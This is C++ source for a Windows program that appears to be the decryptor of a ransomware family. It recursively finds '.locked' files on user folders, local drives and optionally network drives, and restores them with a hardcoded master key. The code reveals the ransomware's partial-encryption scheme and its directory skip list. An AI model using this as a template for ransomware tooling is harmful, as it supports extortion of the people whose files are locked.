#pragma comment(linker, "/SUBSYSTEM:WINDOWS")
#pragma comment(linker, "/ENTRY:wWinMainCRTStartup")

#include <windows.h>
#include <wincrypt.h>
#include <shlwapi.h>
#include "hkdf.h"
#include "poly1305.h"
#include "curve25519-donna.h"
#include "xchacha20.h"

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shlwapi.lib")

const uint8_t basepoint[32] = { 9 };
const DWORD BufferSize = 1048576;
const uint32_t CRYPTO_VERSION = 0x00020002; // v2.2 (XChaCha20)

#define ENABLE_NETWORK_SCAN 1    // Set to 0 to disable network scanning

uint8_t master_private[32] = {
    'd',  'e',  'c',  'r',  'y',  'p',  't',  'p',  'a',  't',
    't',  'e',  'r',  'n',  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00
};

#pragma pack(push, 1)
struct FileMetadata {
    uint32_t version;
    uint8_t ephemeral_public[32];
    uint8_t nonce[24];             
    uint8_t encryption_mode;
    uint64_t original_size;
    uint8_t poly1305_tag[16];
    uint32_t metadata_checksum;
};
#pragma pack(pop)

enum EncryptionMode {
    MODE_FULL = 1,
    MODE_HEADER = 2,
    MODE_PARTIAL_50 = 3,
    MODE_PARTIAL_20 = 4
};

struct EncryptionRegion {
    LONGLONG start;
    LONGLONG size;
};

const wchar_t* skipDirs[] = {
    L"Windows", L"Program Files", L"Program Files (x86)",
    L"ProgramData", L"$Recycle.Bin", L"System Volume Information"
};

BOOL ShouldSkipDirectory(const wchar_t* dirname) {
    for (size_t i = 0; i < sizeof(skipDirs) / sizeof(skipDirs[0]); i++) {
        if (_wcsicmp(dirname, skipDirs[i]) == 0) {
            return TRUE;
        }
    }
    return FALSE;
}

BOOL WriteFullData(HANDLE hFile, LPBYTE Buffer, DWORD Size) {
    DWORD bytesWritten = 0;
    DWORD totalWritten = 0;
    while (totalWritten < Size) {
        if (!WriteFile(hFile, Buffer + totalWritten, Size - totalWritten, &bytesWritten, NULL) || bytesWritten == 0) {
            return FALSE;
        }
        totalWritten += bytesWritten;
    }
    return TRUE;
}

BOOL ReadFullData(HANDLE hFile, LPBYTE Buffer, DWORD Size) {
    DWORD bytesRead = 0;
    DWORD totalRead = 0;
    while (totalRead < Size) {
        if (!ReadFile(hFile, Buffer + totalRead, Size - totalRead, &bytesRead, NULL) || bytesRead == 0) {
            return FALSE;
        }
        totalRead += bytesRead;
    }
    return TRUE;
}

BOOL ValidateMetadata(const FileMetadata* meta, LONGLONG encryptedFileSize) {
    if (meta->version != CRYPTO_VERSION) return FALSE;
    if (meta->original_size == 0) return FALSE;
    if (meta->original_size > (UINT64_MAX - sizeof(FileMetadata))) return FALSE;
    if ((LONGLONG)(meta->original_size + sizeof(FileMetadata)) != encryptedFileSize) return FALSE;
    if (meta->encryption_mode < MODE_FULL || meta->encryption_mode > MODE_PARTIAL_20) return FALSE;

    if (meta->original_size <= 1048576) {
        if (meta->encryption_mode != MODE_FULL) return FALSE;
    }
    else if (meta->original_size <= 5242880) {
        if (meta->encryption_mode != MODE_HEADER) return FALSE;
    }
    else if (meta->original_size <= 52428800) {
        if (meta->encryption_mode != MODE_PARTIAL_50) return FALSE;
    }
    else {
        if (meta->encryption_mode != MODE_PARTIAL_20) return FALSE;
    }

    uint32_t crc = 0;
    for (size_t i = 0; i < sizeof(FileMetadata) - sizeof(uint32_t); i++) {
        crc = (crc << 8) ^ ((uint8_t*)meta)[i];
    }
    if (crc != meta->metadata_checksum) return FALSE;

    return TRUE;
}

BOOL CalculateRegions(LONGLONG fileSize, EncryptionMode mode, EncryptionRegion* regions, int* regionCount) {
    *regionCount = 0;

    switch (mode) {
    case MODE_FULL:
        regions[0].start = 0;
        regions[0].size = fileSize;
        *regionCount = 1;
        return TRUE;

    case MODE_HEADER:
        regions[0].start = 0;
        regions[0].size = min(1048576LL, fileSize);
        *regionCount = 1;
        return TRUE;

    case MODE_PARTIAL_50: {
        LONGLONG partSize = (fileSize * 10) / 100;
        LONGLONG stepSize = partSize;
        if (partSize == 0) return FALSE;
        for (int i = 0; i < 5; i++) {
            LONGLONG start = i * (partSize + stepSize);
            if (start >= fileSize) break;
            regions[i].start = start;
            regions[i].size = min(partSize, fileSize - start);
            (*regionCount)++;
        }
        return (*regionCount > 0);
    }

    case MODE_PARTIAL_20: {
        LONGLONG partSize = (fileSize * 10) / 100;
        if (partSize == 0) return FALSE;
        LONGLONG totalParts = partSize * 3;
        if (totalParts >= fileSize) {
            regions[0].start = 0;
            regions[0].size = fileSize;
            *regionCount = 1;
            return TRUE;
        }
        LONGLONG stepSize = (fileSize - totalParts) / 2;
        for (int i = 0; i < 3; i++) {
            LONGLONG start = (i == 0) ? 0 : (partSize + stepSize) * i;
            if (start >= fileSize) break;
            regions[i].start = start;
            regions[i].size = min(partSize, fileSize - start);
            (*regionCount)++;
        }
        return (*regionCount > 0);
    }

    default:
        return FALSE;
    }
}

BOOL DecryptRegion(HANDLE hFile, LPBYTE Buffer, XChaCha_ctx* ctx,
    LONGLONG startPos, LONGLONG regionSize) {

    if (regionSize <= 0) return FALSE;

    LARGE_INTEGER offset;
    offset.QuadPart = startPos;
    if (!SetFilePointerEx(hFile, offset, NULL, FILE_BEGIN)) {
        return FALSE;
    }

    LONGLONG totalProcessed = 0;
    while (totalProcessed < regionSize) {
        DWORD chunkSize = (regionSize - totalProcessed > BufferSize) ?
            BufferSize : (DWORD)(regionSize - totalProcessed);

        if (!ReadFullData(hFile, Buffer, chunkSize)) {
            return FALSE;
        }

        xchacha_decrypt_bytes(ctx, Buffer, Buffer, chunkSize);

        offset.QuadPart = startPos + totalProcessed;
        if (!SetFilePointerEx(hFile, offset, NULL, FILE_BEGIN)) {
            return FALSE;
        }

        if (!WriteFullData(hFile, Buffer, chunkSize)) {
            return FALSE;
        }

        totalProcessed += chunkSize;
    }

    return TRUE;
}

BOOL DecryptFileRegions(HANDLE hFile, LPBYTE Buffer, uint8_t* key, uint8_t* nonce,
    EncryptionRegion* regions, int regionCount) {

    XChaCha_ctx ctx;
    xchacha_keysetup(&ctx, key, nonce);

    for (int i = 0; i < regionCount; i++) {
        if (!DecryptRegion(hFile, Buffer, &ctx, regions[i].start, regions[i].size)) {
            SecureZeroMemory(&ctx, sizeof(ctx));
            return FALSE;
        }
    }

    SecureZeroMemory(&ctx, sizeof(ctx));
    return TRUE;
}

BOOL VerifyPoly1305MAC(HANDLE hFile, LONGLONG fileSize, uint8_t* poly_key, const uint8_t* expected_tag) {
    poly1305_context ctx;
    poly1305_init(&ctx, poly_key);

    LPBYTE buffer = (LPBYTE)malloc(BufferSize);
    if (!buffer) return FALSE;

    LARGE_INTEGER offset;
    offset.QuadPart = 0;
    SetFilePointerEx(hFile, offset, NULL, FILE_BEGIN);

    LONGLONG remaining = fileSize;
    while (remaining > 0) {
        DWORD toRead = (remaining > BufferSize) ? BufferSize : (DWORD)remaining;
        if (!ReadFullData(hFile, buffer, toRead)) {
            free(buffer);
            return FALSE;
        }
        poly1305_update(&ctx, buffer, toRead);
        remaining -= toRead;
    }

    uint8_t computed_tag[16];
    poly1305_finish(&ctx, computed_tag);

    BOOL valid = poly1305_verify(computed_tag, expected_tag);

    free(buffer);
    return valid;
}

bool decryptFile(const wchar_t* filepath) {
    HANDLE hFile = CreateFileW(filepath, GENERIC_READ | GENERIC_WRITE, 0, NULL,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        return false;
    }

    LARGE_INTEGER fileSizeLI;
    if (!GetFileSizeEx(hFile, &fileSizeLI)) {
        CloseHandle(hFile);
        return false;
    }
    LONGLONG totalSize = fileSizeLI.QuadPart;

    if (totalSize < (LONGLONG)sizeof(FileMetadata)) {
        CloseHandle(hFile);
        return false;
    }

    FileMetadata meta;
    LARGE_INTEGER metaOffset;
    metaOffset.QuadPart = totalSize - sizeof(FileMetadata);
    if (!SetFilePointerEx(hFile, metaOffset, NULL, FILE_BEGIN)) {
        CloseHandle(hFile);
        return false;
    }

    DWORD bytesRead = 0;
    if (!ReadFile(hFile, &meta, sizeof(meta), &bytesRead, NULL) || bytesRead != sizeof(meta)) {
        CloseHandle(hFile);
        return false;
    }

    if (!ValidateMetadata(&meta, totalSize)) {
        CloseHandle(hFile);
        return false;
    }

    LONGLONG fileSize = (LONGLONG)meta.original_size;

    uint8_t shared_secret[32];
    curve25519_donna(shared_secret, master_private, meta.ephemeral_public);

    uint8_t xchacha_key[32];
    uint8_t poly_key[32];
    uint8_t okm[64];
    HKDF_SHA512((const uint8_t*)"filecrypto-v2.2", 15,
        shared_secret, 32,
        (const uint8_t*)"key-derivation", 14,
        okm, 64);
    memcpy(xchacha_key, okm, 32);
    memcpy(poly_key, okm + 32, 32);
    SecureZeroMemory(okm, 64);

    if (!VerifyPoly1305MAC(hFile, fileSize, poly_key, meta.poly1305_tag)) {
        CloseHandle(hFile);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        return false;
    }

    LPBYTE buffer = (LPBYTE)malloc(BufferSize);
    if (!buffer) {
        CloseHandle(hFile);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        return false;
    }

    EncryptionRegion regions[10];
    int regionCount = 0;

    if (!CalculateRegions(fileSize, (EncryptionMode)meta.encryption_mode, regions, &regionCount) ||
        regionCount == 0) {
        free(buffer);
        CloseHandle(hFile);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        return false;
    }

    BOOL success = DecryptFileRegions(hFile, buffer, xchacha_key, meta.nonce, regions, regionCount);

    if (!success) {
        free(buffer);
        CloseHandle(hFile);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        return false;
    }

    metaOffset.QuadPart = fileSize;
    if (!SetFilePointerEx(hFile, metaOffset, NULL, FILE_BEGIN)) {
        free(buffer);
        CloseHandle(hFile);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        return false;
    }

    if (!SetEndOfFile(hFile)) {
        free(buffer);
        CloseHandle(hFile);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        return false;
    }

    CloseHandle(hFile);

    wchar_t finalPath[MAX_PATH];
    wcscpy_s(finalPath, MAX_PATH, filepath);
    size_t len = wcslen(finalPath);
    if (len > 7 && _wcsicmp(finalPath + len - 7, L".locked") == 0) {
        finalPath[len - 7] = L'\0';
    }

    if (!MoveFileExW(filepath, finalPath, MOVEFILE_REPLACE_EXISTING)) {
        free(buffer);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        return false;
    }

    SecureZeroMemory(shared_secret, 32);
    SecureZeroMemory(xchacha_key, 32);
    SecureZeroMemory(poly_key, 32);

    free(buffer);
    return true;
}

void ProcessDirectory(const wchar_t* path) {
    wchar_t searchPath[MAX_PATH];
    if (wcslen(path) + 3 >= MAX_PATH) return;

    wcscpy_s(searchPath, MAX_PATH, path);
    wcscat_s(searchPath, MAX_PATH, L"\\*");

    WIN32_FIND_DATAW findData;
    HANDLE hFind = FindFirstFileW(searchPath, &findData);

    if (hFind == INVALID_HANDLE_VALUE) {
        return;
    }

    do {
        if (wcscmp(findData.cFileName, L".") == 0 || wcscmp(findData.cFileName, L"..") == 0) {
            continue;
        }

        wchar_t fullPath[MAX_PATH];
        if (wcslen(path) + wcslen(findData.cFileName) + 2 >= MAX_PATH) {
            continue;
        }

        wcscpy_s(fullPath, MAX_PATH, path);
        wcscat_s(fullPath, MAX_PATH, L"\\");
        wcscat_s(fullPath, MAX_PATH, findData.cFileName);

        if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            if (!ShouldSkipDirectory(findData.cFileName)) {
                ProcessDirectory(fullPath);
            }
        }
        else {
            size_t len = wcslen(findData.cFileName);
            if (len > 7 && _wcsicmp(findData.cFileName + len - 7, L".locked") == 0) {
                decryptFile(fullPath);
            }
        }
    } while (FindNextFileW(hFind, &findData));

    FindClose(hFind);
}

// netscan module
#if ENABLE_NETWORK_SCAN
#include "netscan.h"
#endif

int WINAPI wWinMain(_In_ HINSTANCE hInstance,
    _In_opt_ HINSTANCE hPrevInstance,
    _In_ LPWSTR lpCmdLine,
    _In_ int nShowCmd
) {
    // ========== LOCAL DECRYPTION (Always runs) ==========
    wchar_t userProfile[MAX_PATH];
    if (GetEnvironmentVariableW(L"USERPROFILE", userProfile, MAX_PATH)) {
        wchar_t desktop[MAX_PATH];
        wchar_t documents[MAX_PATH];
        wchar_t pictures[MAX_PATH];

        wcscpy_s(desktop, MAX_PATH, userProfile);
        wcscat_s(desktop, MAX_PATH, L"\\Desktop");
        ProcessDirectory(desktop);

        wcscpy_s(documents, MAX_PATH, userProfile);
        wcscat_s(documents, MAX_PATH, L"\\Documents");
        ProcessDirectory(documents);

        wcscpy_s(pictures, MAX_PATH, userProfile);
        wcscat_s(pictures, MAX_PATH, L"\\Pictures");
        ProcessDirectory(pictures);
    }

    DWORD drivesMask = GetLogicalDrives();
    for (DWORD i = 0; i < 26; i++) {
        if (drivesMask & (1 << i)) {
            wchar_t drivePath[4] = { (wchar_t)(L'A' + i), L':', L'\\', L'\0' };
            UINT driveType = GetDriveTypeW(drivePath);

            if (driveType == DRIVE_FIXED || driveType == DRIVE_REMOVABLE) {
                ProcessDirectory(drivePath);
            }
        }
    }

    // ========== NETWORK DECRYPTION (Optional - controlled by flag) ==========
#if ENABLE_NETWORK_SCAN
    // Decrypt network drives if feature is enabled
    NetScan::ProcessConnectedNetworkDrives();
#endif
    // ========================================================================

    return 0;
}